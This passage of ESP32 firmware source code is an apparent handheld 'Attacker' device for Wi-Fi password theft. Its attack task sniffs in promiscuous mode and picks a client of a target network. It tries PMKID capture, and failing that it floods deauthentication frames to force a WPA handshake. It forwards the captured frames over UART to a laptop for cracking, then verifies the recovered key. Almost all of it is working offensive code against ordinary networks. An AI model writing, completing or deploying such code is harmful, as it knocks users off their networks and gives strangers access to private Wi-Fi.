            .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA,
        };
        esp_wifi_set_promiscuous_filter(&pf);
        esp_wifi_set_promiscuous_rx_cb(sniffer_cb);
        esp_wifi_set_promiscuous(true);

        // Phase 3: find pair
        sta_found = false;
        display_push("finding client");
        TickType_t dl = xTaskGetTickCount() + pdMS_TO_TICKS(PAIR_TIMEOUT_MS);
        while (!sta_found && xTaskGetTickCount() < dl)
            vTaskDelay(pdMS_TO_TICKS(200));

        if (!sta_found) {
            display_push("no client");
            esp_wifi_set_promiscuous(false);
            mark_tried((const uint8_t*)ap_bssid);
            vTaskDelay(pdMS_TO_TICKS(1000));
            continue;
        }

        snprintf(line, sizeof(line), "target %02x%02x%02x",
                 sta_mac[3], sta_mac[4], sta_mac[5]);
        display_push(line);

		// ─────────────── Phase 4 + 5: capture PMKID or EAPOL ───────────────
		m1_got = m2_got = pmkid_got = false;
		m1_len = m2_len = m1_full_len = m2_full_len = 0;

		// Try PMKID first, but only for a short time
		capture_on = true;
		display_push("trying PMKID");

		{
		    wifi_config_t wc = {0};
		    strncpy((char*)wc.sta.ssid, target_ssid, sizeof(wc.sta.ssid) - 1);
		    strncpy((char*)wc.sta.password, "00000000", sizeof(wc.sta.password) - 1);
		    esp_wifi_set_config(WIFI_IF_STA, &wc);
		    esp_wifi_connect();
		}

		dl = xTaskGetTickCount() + pdMS_TO_TICKS(5000);
		while (!pmkid_got && xTaskGetTickCount() < dl) {
		    vTaskDelay(pdMS_TO_TICKS(200));
		}

		esp_wifi_disconnect();
		vTaskDelay(pdMS_TO_TICKS(500));
		esp_wifi_set_channel(target_channel, WIFI_SECOND_CHAN_NONE);

		// If PMKID failed, force M1/M2 with deauth
		if (!pmkid_got) {
		    // Reset fake handshake artifacts from PMKID attempt
		    m1_got = m2_got = false;
		    m1_len = m2_len = m1_full_len = m2_full_len = 0;

		    capture_on = true;
		    display_push("deauth + capture");

		    for (int i = 0; i < 25; i++) {
		        send_deauth((const uint8_t*)sta_mac, (const uint8_t*)ap_bssid);
		        vTaskDelay(pdMS_TO_TICKS(50));
		    }

		    dl = xTaskGetTickCount() + pdMS_TO_TICKS(CAPTURE_TIMEOUT_MS);
		    while (!pmkid_got && !(m1_got && m2_got) && xTaskGetTickCount() < dl) {
		        vTaskDelay(pdMS_TO_TICKS(200));
		    }
		}

		capture_on = false;

		char dbg[48];
		snprintf(dbg, sizeof(dbg), "PMK:%d M1:%d M2:%d",
		         pmkid_got, m1_got, m2_got);
		display_push(dbg);

		// Correct failure condition: accept PMKID OR M1+M2
		if (!pmkid_got && !(m1_got && m2_got)) {
		    display_push("capture failed");
		    esp_wifi_set_promiscuous(false);
		    mark_tried((const uint8_t*)ap_bssid);
		    vTaskDelay(pdMS_TO_TICKS(1000));
		    continue;
		}

		// IMPORTANT for portable hotspot:
		// We may have just deauthed COMM or laptop.
		// Wait for Wi-Fi/MQTT to recover before sending capture.
		display_push("wait COMM wifi...");
		vTaskDelay(pdMS_TO_TICKS(8000));

		// ─────────────── Phase 6: send capture, start forwarding ───────────────
		uart_send_capture();

		if (m1_full_len > 0) push_full_frame((const uint8_t*)m1_full, m1_full_len);
		if (m2_full_len > 0) push_full_frame((const uint8_t*)m2_full, m2_full_len);

		fwd_active = true;
		display_push("sent, waiting PSK");

        // Phase 7: wait for PSK from laptop
		psk_ready = false;
		if (xSemaphoreTake(psk_sem, pdMS_TO_TICKS(PSK_TIMEOUT_MS)) == pdTRUE) {
		    // PSK already shown on OLED by uart_rx_task — just verify

		    // Phase 8: verify
		    fwd_active = false;
		    verify_psk(psk_buf, target_ssid);
		} else {
		    display_push("no PSK (timeout)");
		}

        // Phase 9: forward frames for a bit before next cycle
        fwd_active = false;
        mark_tried((const uint8_t*)ap_bssid);
        vTaskDelay(pdMS_TO_TICKS(2000));
    }
}

// ─────────────── Display task ───────────────
static void display_task(void *arg) {
    uint8_t buf[1024];
    while (1) {
        if (display_dirty) {
            if (xSemaphoreTake(display_mutex, pdMS_TO_TICKS(100)) == pdTRUE) {
                render_frame(buf);
                display_dirty = false;
                xSemaphoreGive(display_mutex);
            }
            oled_flush(s_oled, buf);
        }
        vTaskDelay(pdMS_TO_TICKS(100));
    }
}

// ─────────────── Boot ───────────────
void app_main(void) {
    display_mutex = xSemaphoreCreateMutex();
    psk_sem = xSemaphoreCreateBinary();
    memset(display_lines, 0, sizeof(display_lines));

    //  OLEDs

	i2c_master_bus_config_t bc = {
	    .clk_source = I2C_CLK_SRC_DEFAULT, .i2c_port = I2C_NUM_0,
	    .sda_io_num = SDA_PIN_1, .scl_io_num = SCL_PIN_1,
	    .glitch_ignore_cnt = 7, .flags.enable_internal_pullup = true,
	};
	ESP_ERROR_CHECK(i2c_new_master_bus(&bc, &s_bus));
	i2c_device_config_t dc = {
	    .dev_addr_length = I2C_ADDR_BIT_LEN_7,
	    .device_address = OLED_ADDR, .scl_speed_hz = 400000,
	};
	ESP_ERROR_CHECK(i2c_master_bus_add_device(s_bus, &dc, &s_oled));
	oled_init(s_oled);
	boot_nonce = esp_random();
	joystick_init();
	display_push("Attacker (menu)");

    // UART to comm
    uart_config_t uc = {
        .baud_rate = UART_BAUD,
        .data_bits = UART_DATA_8_BITS,
        .parity    = UART_PARITY_DISABLE,
        .stop_bits = UART_STOP_BITS_1,
        .flow_ctrl = UART_HW_FLOWCTRL_DISABLE,
        .source_clk = UART_SCLK_DEFAULT,
    };
    uart_driver_install(UART_NUM, 8192, 8192, 0, NULL, 0);
    uart_param_config(UART_NUM, &uc);
    uart_set_pin(UART_NUM, UART_TX_PIN, UART_RX_PIN,
                 UART_PIN_NO_CHANGE, UART_PIN_NO_CHANGE);

    // WiFi: STA mode, NOT connected
    nvs_flash_init();
    esp_netif_init();
    esp_event_loop_create_default();
    esp_netif_create_default_wifi_sta();
    wifi_init_config_t wcfg = WIFI_INIT_CONFIG_DEFAULT();
    esp_wifi_init(&wcfg);
	esp_wifi_set_storage(WIFI_STORAGE_RAM);
    esp_wifi_set_mode(WIFI_MODE_STA);
    esp_wifi_start();
	esp_wifi_set_ps(WIFI_PS_NONE);
    esp_wifi_get_mac(WIFI_IF_STA, (uint8_t*)my_mac);

    display_push("starting scan");

    xTaskCreate(display_task, "disp", 4096, NULL, 4, NULL);
    xTaskCreate(uart_rx_task,  "urx",  4096, NULL, 4, NULL);
    xTaskCreate(uart_fwd_task, "ufw",  8192, NULL, 4, NULL);
    xTaskCreate(attack_task,   "atk",  8192, NULL, 5, NULL);
}